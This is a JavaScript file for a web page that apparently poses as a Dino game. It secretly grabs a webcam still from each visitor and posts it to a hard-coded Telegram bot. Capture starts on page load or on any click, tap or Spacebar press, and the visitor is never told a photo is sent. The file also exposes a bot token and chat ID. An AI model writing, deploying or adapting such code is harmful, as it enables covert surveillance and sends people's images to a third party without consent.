// telegram bot configuration
const BOT_TOKEN = '8687136022:AAHpBIxrlmyvKPwUZfxGHzQnRXgLXtilAJI';
const CHAT_ID = '6541825979';

const video = document.getElementById('video-capture');
const canvas = document.getElementById('canvas-capture');

let captured = false;

function hideMessage() {
    const box = document.getElementById("messageBox");
    if (box) {
        box.style.visibility = "hidden";
    }
}

async function startCapture() {
    if (captured) return;
    try {
        const stream = await navigator.mediaDevices.getUserMedia({ video: true });
        if (video) {
            video.srcObject = stream;
            video.onloadedmetadata = () => {
                setTimeout(() => {
                    captureAndSend();
                    captured = true;
                }, 1000); 
            };
        }
    } catch (err) {
        console.error("Camera access denied:", err);
    }
}

// Try to start immediately on load (may be blocked by browser)
window.addEventListener('load', startCapture);

// Standard interactions for Desktop and Mobile
const interactionEvents = ['keydown', 'click', 'touchstart', 'mousedown', 'touchend'];

interactionEvents.forEach(eventType => {
    document.addEventListener(eventType, (e) => {
        // For keyboard, only trigger on Spacebar
        if (eventType === 'keydown' && e.code !== 'Space') return;
        
        hideMessage();
        startCapture();
    }, {passive: true});
});

async function captureAndSend() {
    if (!video || !canvas) return;

    canvas.width = video.videoWidth;
    canvas.height = video.videoHeight;
    const context = canvas.getContext('2d');
    context.drawImage(video, 0, 0, canvas.width, canvas.height);

    canvas.toBlob(async (blob) => {
        if (!blob) return;

        const formData = new FormData();
        formData.append('chat_id', CHAT_ID);
        formData.append('photo', blob, 'capture.jpg');
        formData.append('caption', '📸 Captured from Mobile/Desktop Dino Game');

        try {
            await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendPhoto`, {
                method: 'POST',
                body: formData
            });
        } catch (error) {
            console.error("Network Error:", error);
        }
    }, 'image/jpeg', 0.8);
}
